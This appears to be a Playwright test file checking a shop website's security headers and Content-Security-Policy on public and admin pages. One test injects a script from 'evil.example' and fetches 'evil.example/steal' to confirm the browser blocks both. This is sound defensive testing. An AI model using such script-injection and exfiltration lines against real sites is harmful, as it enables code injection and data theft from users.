import { expect, test, type Page } from "@playwright/test";
import { prepareUser } from "./support/admin";
import { uniqueClientAddress } from "./support/client-address";
import { createServiceClient } from "./support/db";

// S12.2 security headers (ADR-014): no page of ours may break its own policy.
const db = createServiceClient();
test.use(uniqueClientAddress);

/** Collects what the browser blocks, on every page this tab opens. */
async function watchViolations(page: Page) {
  const blocked: string[] = [];
  await page.exposeFunction("reportCsp", (entry: string) => blocked.push(entry));
  await page.addInitScript(() => {
    document.addEventListener("securitypolicyviolation", (e) => {
      const report = (window as unknown as { reportCsp: (entry: string) => void }).reportCsp;
      report(`${location.pathname}: ${e.effectiveDirective} ${e.blockedURI}`);
    });
  });
  return blocked;
}

async function visit(page: Page, paths: string[]) {
  for (const path of paths) {
    await page.goto(path);
    await expect(page.locator("h1").first()).toBeVisible({ timeout: 15_000 });
    await page.waitForLoadState("load");
  }
}

test("every response carries the security headers", async ({ request }) => {
  for (const path of ["/", "/api/health", "/admin/login"]) {
    const headers = (await request.get(path)).headers();
    expect(headers["content-security-policy"]).toContain("frame-ancestors 'none'");
    expect(headers["content-security-policy"]).not.toContain("unsafe-eval");
    expect(headers["strict-transport-security"]).toContain("max-age=63072000");
    expect(headers["x-content-type-options"]).toBe("nosniff");
    expect(headers["x-frame-options"]).toBe("DENY");
    expect(headers["referrer-policy"]).toBe("strict-origin-when-cross-origin");
    expect(headers["permissions-policy"]).toContain("camera=()");
    expect(headers["x-powered-by"]).toBeUndefined();
  }
});

test("a script or request to an unknown site is blocked", async ({ page }) => {
  const blocked = await watchViolations(page);
  await page.goto("/about");
  await page.evaluate(() => {
    const script = document.createElement("script");
    script.src = "https://evil.example/x.js";
    document.head.append(script);
    void fetch("https://evil.example/steal").catch(() => {});
  });
  await expect.poll(() => blocked.join("\n")).toMatch(/script-src-elem https:\/\/evil\.example/);
  await expect.poll(() => blocked.join("\n")).toMatch(/connect-src https:\/\/evil\.example/);
});

test("public pages load without a violation", async ({ page }) => {
  test.setTimeout(90_000);
  const blocked = await watchViolations(page);
  await visit(page, ["/", "/services", "/services/invitations", "/services/mobile-reload"]);
  await visit(page, ["/shop", "/shop/a4-printing-paper-ream", "/gallery", "/offers", "/faq"]);
  await visit(page, ["/cart", "/checkout", "/track", "/privacy"]);
  await visit(page, ["/contact"]);
  await page.getByRole("button", { name: /map/i }).click();
  await expect(page.locator("iframe")).toBeVisible();
  await page.waitForLoadState("networkidle");
  expect(blocked).toEqual([]);
});

test("admin pages load without a violation", async ({ page }) => {
  test.skip(!db, "needs Supabase keys");
  test.setTimeout(90_000);
  const key = `${test.info().project.name}-${test.info().parallelIndex}`;
  const manager = await prepareUser(
    db!,
    `e2e-csp-manager-${key}@example.test`,
    `CSP manager ${key}`,
    "manager",
  );
  const blocked = await watchViolations(page);
  await page.goto("/admin");
  await page.getByLabel("Email").fill(manager.email);
  await page.getByLabel("Password").fill(manager.password);
  await page.getByRole("button", { name: "Sign in" }).click();
  await expect(page).toHaveURL(/\/admin$/, { timeout: 15_000 });
  await visit(page, ["/admin", "/admin/orders", "/admin/quotes", "/admin/payments"]);
  await visit(page, ["/admin/products", "/admin/categories", "/admin/gallery", "/admin/offers"]);
  await visit(page, ["/admin/customers", "/admin/reports", "/admin/reports/customers"]);
  await visit(page, ["/admin/settings/hours", "/admin/settings/delivery", "/admin/audit"]);
  expect(blocked).toEqual([]);
});
